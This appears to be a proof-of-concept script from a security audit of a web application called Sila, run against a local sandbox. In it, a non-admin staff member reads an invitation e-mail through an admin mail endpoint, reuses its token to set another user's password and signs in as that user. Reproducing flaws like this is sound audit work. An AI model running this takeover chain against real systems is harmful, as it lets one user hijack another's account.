// SR (second audit, 14 December 2026), on SR's stand only (SANDBOX=on, as sila-ru runs): a member of Sila's own company,
// not its admin (S-37, i.tarasov), reads the e-mails Sila sent (GET /api/admin/mail/recent: their text in a sandbox),
// takes the link of an invitation sent to someone else (S-46, sr.pending@example.com), sets that person's password with
// it (POST /api/auth/invite/accept) and signs in as them.
//   BASE=http://localhost:8108 FIXTURE_PASSWORD=… node mail-takeover.mjs
import { signIn, nobody } from "./lib.mjs";
const staff = await signIn("i.tarasov@sila.ru");
const mail = await staff.get("/api/admin/mail/recent?to=sr.pending@example.com");
console.log("mail/recent as a Sila member:", mail.status, Array.isArray(mail.body) ? `${mail.body.length} e-mails` : mail.body);
const text = (mail.body ?? []).map((m) => m.text ?? "").join("\n");
const token = /accept\/\?token=([A-Za-z0-9_-]+)/.exec(text)?.[1];
console.log("an invitation link in the text:", token ? "yes" : "no");
if (!token) process.exit(1);
const pw = "sr-taken-over-" + Math.random().toString(36).slice(2, 10) + "-2026";
const acc = await nobody().post("/api/auth/invite/accept", { token, password: pw });
console.log("invite/accept with the link from the mail reader:", acc.status, JSON.stringify(acc.body).slice(0, 120));
const as = await signIn("sr.pending@example.com", pw).catch((e) => ({ error: e.message }));
console.log("signed in as sr.pending@example.com with the password the staff member chose:", as.error ? `no (${as.error})` : `yes, seat ${as.me?.seat}`);
